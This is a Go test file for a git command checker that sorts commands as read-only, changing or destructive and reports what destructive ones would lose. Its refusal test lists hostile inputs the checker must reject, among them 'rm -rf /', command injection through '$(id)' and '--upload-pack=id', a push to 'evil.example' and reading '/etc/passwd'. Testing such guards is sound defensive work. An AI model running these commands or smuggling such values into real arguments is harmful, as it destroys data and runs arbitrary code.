package repo

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func demo(t *testing.T) (*Repo, *State) {
	t.Helper()
	r, err := Demo(filepath.Join(t.TempDir(), "demo"))
	if err != nil {
		t.Fatal(err)
	}
	st, err := r.State()
	if err != nil {
		t.Fatal(err)
	}
	return r, st
}

func TestDemoState(t *testing.T) {
	r, st := demo(t)
	d := st.Describe()
	for _, want := range []string{"Current branch: feature/rate-limits (no upstream)", "Remotes: origin", "Local branches: feature/rate-limits, fix/login-timeout, main",
		"   M app.py", "  ?? notes.txt", "WIP: rate limits", "Merge fix/login-timeout"} {
		if !strings.Contains(d, want) {
			t.Errorf("missing %q in:\n%s", want, d)
		}
	}
	again, _ := Demo(filepath.Dir(r.Dir))
	if st2, _ := again.State(); st2.Print != st.Print {
		t.Error("a reset demo isn't the same")
	}
}

func TestDemoLeavesOtherFoldersAlone(t *testing.T) {
	d := t.TempDir()
	os.WriteFile(filepath.Join(d, "mine.txt"), []byte("x"), 0o600)
	if _, err := Demo(d); err == nil {
		t.Error("took over a folder that isn't a demo")
	}
}

func TestLevels(t *testing.T) {
	_, st := demo(t)
	for text, want := range map[string]Level{
		"git status": Read, "git diff HEAD": Read, "git log -3 --oneline": Read, "git log main..HEAD": Read, "git branch": Read, "git branch --merged main": Read,
		"git stash list": Read, "git clean -nd": Read, "git log --oneline -n 3": Read, "git show HEAD": Read, "git remote -v": Read,
		"git switch main": Change, "git checkout main": Change, "git checkout -b x": Change, "git checkout HEAD~1": Change, "git branch new": Change,
		"git branch -d fix/login-timeout": Change, "git reset --soft HEAD~1": Change, "git reset HEAD~1": Change, "git restore --staged app.py": Change,
		"git push -u origin feature/rate-limits": Change, `git commit -m "Fix: a & b; (c)"`: Change, "git stash -u": Change, "git add notes.txt": Change,
		"git revert --no-edit HEAD": Change, "git stash apply stash@{0}": Change,
		"git reset --hard": Destroy, "git reset --hard HEAD~1": Destroy, "git clean -fd": Destroy, "git clean -xdf": Destroy, "git restore .": Destroy,
		"git restore -SW .": Destroy, "git checkout .": Destroy, "git checkout -- app.py": Destroy, "git checkout app.py": Destroy, "git checkout main app.py": Destroy,
		"git checkout -f main": Destroy, "git branch -D x": Destroy, "git branch -df x": Destroy, "git branch -f main HEAD~1": Destroy, "git branch -M main": Destroy,
		"git push --force": Destroy, "git push -uf origin main": Destroy, "git push --force-with-lease origin main": Destroy, "git push origin +main": Destroy,
		"git push origin :main": Destroy, "git push origin --delete main": Destroy, "git stash drop": Destroy, "git stash clear": Destroy, "git rebase main": Destroy,
		"git switch -C main": Destroy, "git switch --discard-changes main": Destroy, "git rm app.py": Destroy, "git tag -d v1": Destroy, "git merge --abort": Destroy,
	} {
		c, err := Check(text, st)
		if err != nil {
			t.Errorf("%s: refused: %v", text, err)
		} else if c.Level != want {
			t.Errorf("%s: %v, want %v", text, c.Level, want)
		}
	}
}

func TestRefused(t *testing.T) {
	_, st := demo(t)
	for _, text := range []string{"", "git", "rm -rf /", "git status; rm x", "git status && ls", "git log | head", "git log > f", "git show $(id)", "git show `id`",
		"git push origin <branch>", "git -c core.pager=id log", "git --git-dir=x status", "git config alias.x !id", "git filter-branch", "git diff --output=x",
		"git diff --outp=x", "git diff --ext-diff", "git reset --har", "git push --upload-pack=id origin", "git push --receive-pack=id", "git push --exec=id origin",
		"git push --rec=id origin", "git fetch ext::id", "git push https://evil.example/x main", "git pull /tmp/x", "git rebase -i main", "git rebase -x id main", "git rebase --exec id main",
		"git grep -Oid x", "git log\nid", "git commit -F /etc/passwd", "git commit -m 'open", "git remote add x y", "git reflog expire --all", "git log --output=x",
		"git diff --no-index a b", "git stash branch x", "git clone x", "git push --mirror", "git log -n"} {
		if c, err := Check(text, st); err == nil {
			t.Errorf("accepted %q as %v", text, c.Level)
		}
	}
}

func effects(t *testing.T, r *Repo, st *State, cmds ...string) string {
	t.Helper()
	var list []*Command
	for _, s := range cmds {
		c, err := Check(s, st)
		if err != nil {
			t.Fatal(err)
		}
		list = append(list, c)
	}
	var out []string
	for _, e := range r.Effects(list, st) {
		mark := ""
		if e.Lost {
			mark = "!"
		}
		out = append(out, mark+e.Text+": "+strings.Join(e.Items, ", "))
	}
	return strings.Join(out, " | ")
}

func TestEffectsNameWhatIsLost(t *testing.T) {
	r, st := demo(t)
	wip := ""
	for _, c := range st.Commits {
		if c.Subject == "WIP: rate limits" {
			wip = c.Hash + " " + c.Subject
		}
	}
	for cmd, want := range map[string]string{
		"git checkout -- .":                      "!Changes that will be lost: app.py | Not touched: notes.txt",
		"git reset --hard":                       "!Changes that will be lost: app.py | Not touched: notes.txt",
		"git reset --hard HEAD~1":                "!Changes that will be lost: app.py | !Commits that will be lost: " + wip + " | Not touched: notes.txt",
		"git clean -fd":                          "!Files that will be deleted for good: notes.txt",
		"git branch -D fix/login-timeout":        "Safe to delete: Every commit on fix/login-timeout is also somewhere else",
		"git restore login.py":                   "Nothing to lose right now: git restore login.py | Not touched: notes.txt",
		"git push -u origin feature/rate-limits": "Uploads to origin: " + wip,
	} {
		if got := effects(t, r, st, cmd); got != want {
			t.Errorf("%s\n got %s\nwant %s", cmd, got, want)
		}
	}
	if got := effects(t, r, st, "git reset --hard", "git clean -fd"); strings.Contains(got, "Not touched") {
		t.Error(got)
	}
}

// What Effects promises must be what really happens.
func TestEffectsMatchReality(t *testing.T) {
	r, st := demo(t)
	c, _ := Check("git reset --hard HEAD~1", st)
	if out, err := r.Run(context.Background(), c); err != nil {
		t.Fatal(out)
	}
	after, _ := r.State()
	if len(after.Files) != 1 || after.Files[0].Path != "notes.txt" || strings.Contains(after.Describe(), "WIP") {
		t.Errorf("%+v", after.Files)
	}
	if after.Print == st.Print {
		t.Error("the fingerprint didn't change")
	}
}
